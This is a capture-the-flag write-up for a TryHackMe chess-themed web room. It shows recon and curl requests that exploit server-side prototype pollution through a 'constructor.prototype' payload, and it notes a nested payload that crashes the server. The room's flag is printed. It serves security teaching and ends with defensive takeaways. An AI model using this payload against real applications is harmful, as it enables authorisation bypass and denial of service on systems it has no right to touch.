# Fools Mate, Revenge

![116 Fools Mate, Revenge](../assets/foolsm8v2.jpg)

- **Room:** https://tryhackme.com/room/foolsm8v2
- **Difficulty:** Medium
- **Duration:** 60 min
- **Type:** Challenge — web, server-side prototype pollution; single flag, no shell
- **Creator:** Not stated on the room page
- **Official description:** "Do you have what it takes to defeat me and claim your prize?"

## Learning objectives

- Recognise when a security check has moved server-side and why replaying a previous client-side bypass no longer works.
- Enumerate a small JSON API from client-side JavaScript (`/js/app.js`) instead of brute-forcing paths.
- Understand JavaScript prototype-chain property lookup: `session.config.unlocked` resolves through `Object.prototype` if `config` has no own `unlocked` property.
- Exploit server-side prototype pollution (CWE-1321) through an unsafe recursive deep-merge of user-controlled JSON.
- Bypass a naive `__proto__` filter using the equivalent `constructor.prototype` gadget.
- Recognise the denial-of-service side effect of unguarded recursion (CWE-674) and why payload shape matters.

## Tools used

Browser with Developer Tools (Network tab), `nmap`, `curl` with a cookie jar, and optionally Burp Suite Repeater or `jq`.

## Diagrams

### The gate moved server-side

```mermaid
flowchart TD
    A["Player plays rook a1 to a8"] --> B[Server accepts checkmate]
    B --> C{"session.config.unlocked truthy?"}
    C -->|"No"| D["locked: true<br/>No reward for you"]
    C -->|"Yes, via Object.prototype"| E[Flag in JSON response]
    F["POST /api/settings<br/>constructor.prototype.unlocked = true"] --> G[Unsafe deepMerge writes<br/>onto Object.prototype]
    G --> C
```

*Diagram: the reward gate is now a server-side property read — but that property can be satisfied through the prototype chain. Diagram created for this writeup.*

### Attack chain

```mermaid
flowchart LR
    A["nmap: 22 SSH,<br/>3000 HTTP Express"] --> B[Read /js/app.js]
    B --> C["Endpoints: state, move,<br/>reset, settings"]
    C --> D["Mate a1 to a8<br/>returns locked + reason"]
    D --> E["Direct unlocked injection<br/>stripped"]
    E --> F["Pollute via<br/>constructor.prototype"]
    F --> G[Reset board]
    G --> H["Mate again<br/>flag returned"]
```

*Diagram: find the settings merge, pollute the prototype, then replay the mate. Diagram created for this writeup.*

## Methodology

The room text sets the scene: "I see my client-side defences were no match for you, well done, my apprentice! Let's see if you have what it takes to claim your prize." Access the web app at `http://MACHINE_IP:3000`. This is the sequel to Fools Mate — same board, same mate-in-one, but the client-side check is gone.

### 1. Recon

```bash
nmap -p- -sV <MACHINE_IP>
```

```text
22/tcp   open  ssh   OpenSSH 9.6p1 Ubuntu
3000/tcp open  http  Node.js Express framework
|_http-title: Endgame Trainer
```

The "Endgame Trainer" page now has a **Preferences** card (board theme, piece set, move animation) that did not exist in the original room. That new surface is the way in.

### 2. Map the API from client JavaScript

```bash
curl -s http://<MACHINE_IP>:3000/js/app.js
```

Four endpoints:

| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/api/state` | GET | Current board FEN/status |
| `/api/move` | POST | Submit move `{from, to, promotion?}` |
| `/api/reset` | POST | Reset board to starting FEN |
| `/api/settings` | POST | Save preferences `{theme, pieceSet, animationMs}` |

`preMoveCheck()` from the original room is gone; moves submit unconditionally, and the response handler deals with either `data.flag` or `data.locked`. Session cookie is `sid`.

### 3. Confirm the server-side reward gate

The starting position is unchanged: rook a1, Black king g8 boxed in by f7/g7/h7 pawns, mate is a1 → a8.

```bash
curl -s -c cookies.txt http://<MACHINE_IP>:3000/api/state
# {"ok":true,"fen":"6k1/5ppp/8/8/8/8/5PPP/R5K1 w - - 0 1","status":"ongoing","turn":"w"}

curl -s -b cookies.txt -X POST http://<MACHINE_IP>:3000/api/move \
  -H 'Content-Type: application/json' \
  -d '{"from":"a1","to":"a8"}'
```

```json
{"ok":true,"move":"a1a8","fen":"R5k1/5ppp/8/8/8/8/5PPP/6K1 b - - 1 1","status":"checkmate","turn":"b","winner":"white","locked":true,"message":"Checkmate! No reward for you.","reason":"reward gate closed: session.config.unlocked is not set"}
```

The `reason` field names the exact server-side condition: **`session.config.unlocked`** must be truthy.

Dead ends: `POST /api/settings {"unlocked":true}` and `{"config":{"unlocked":true}}` are silently stripped — the response only echoes whitelisted preference fields, and the gate stays locked. Flipping `locked` client-side does nothing; the flag is never sent while locked.

### 4. Prototype pollution via `/api/settings`

The settings endpoint recursively deep-merges the supplied JSON into session state without blocking dangerous keys. The reliable payload uses `constructor.prototype` (the direct `__proto__` form is filtered/unreliable here):

```bash
curl -s -b cookies.txt -X POST http://<MACHINE_IP>:3000/api/settings \
  -H 'Content-Type: application/json' \
  -d '{"theme":"forest","pieceSet":"classic","animationMs":180,"constructor":{"prototype":{"unlocked":true}}}'
# {"ok":true,"preferences":{"theme":"forest","pieceSet":"classic","animationMs":180}}
```

The response never confirms pollution — the effect is only visible on the next gated check. Why it works: the merge recurses into `constructor.prototype`, which is `Object.prototype` itself, writing `unlocked: true` onto the shared root. Afterwards `session.config.unlocked` — a plain property read with no own-property check — falls through the prototype chain and returns `true` for every object in the process, not just this session.

Payload-shape warning: nested-object variants such as `{"constructor":{"prototype":{"config":{"unlocked":true}}}}` crash the merge with HTTP 500, `RangeError: Maximum call stack size exceeded` in `deepMerge`. The flat boolean `unlocked: true` avoids the infinite recursion.

### 5. Claim the flag

```bash
curl -s -b cookies.txt -X POST http://<MACHINE_IP>:3000/api/reset

curl -s -b cookies.txt -X POST http://<MACHINE_IP>:3000/api/move \
  -H 'Content-Type: application/json' \
  -d '{"from":"a1","to":"a8"}'
```

Reset is only needed because the board is already checkmated; the pollution itself survives reset and even new sessions until the Node process restarts. The second mate returns the flag in the JSON response.

**Answer: `THM{pr0t0_p0lluted_th3_r3f3r33}`** — Verify in lab (see note below).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 Fools Mate, Revenge | What is the flag? | `THM{pr0t0_p0lluted_th3_r3f3r33}` — Verify in lab |

Note: Verification — slug `foolsm8v2`, Medium difficulty and 60 min duration verified against the completed-room card; description and the single question verified against the official room page. The locked response, endpoints, dead ends and `constructor.prototype` payload agree across multiple walkthroughs; the `__proto__` form is reported filtered/unreliable by most, so the writeup uses `constructor.prototype`. The flag value is printed in full by one walkthrough, with a second showing the same `THM{pr0t0_p0lluted_th3_` prefix redacted after that — hence Verify in lab. Pollution is process-wide and persistent, so on an already-polluted instance the gate may be open on the first mate.

## Key takeaways

- **Moving a check server-side is necessary but not sufficient** — the server-side code itself must not be manipulable.
- **Never deep-merge untrusted JSON** into application objects; allowlist keys and reject `__proto__`, `constructor` and `prototype` at every nesting level. Blocking only `__proto__` leaves the `constructor.prototype` gadget open.
- **Security decisions should not read prototype-chain properties**; use own-property checks (`Object.hasOwn`) or store authorisation state outside user-writable config.
- **Defence in depth:** `Object.create(null)` for user-data containers, `Object.freeze(Object.prototype)` where feasible, and merge libraries with pollution protection.
- **Unguarded recursive merges are also a DoS risk** (CWE-674): a nested payload crashed the process with a stack overflow.
- **Verbose error reasons leak internal logic** — `session.config.unlocked is not set` handed over the exact target property.

## Sources

- Official room: https://tryhackme.com/room/foolsm8v2
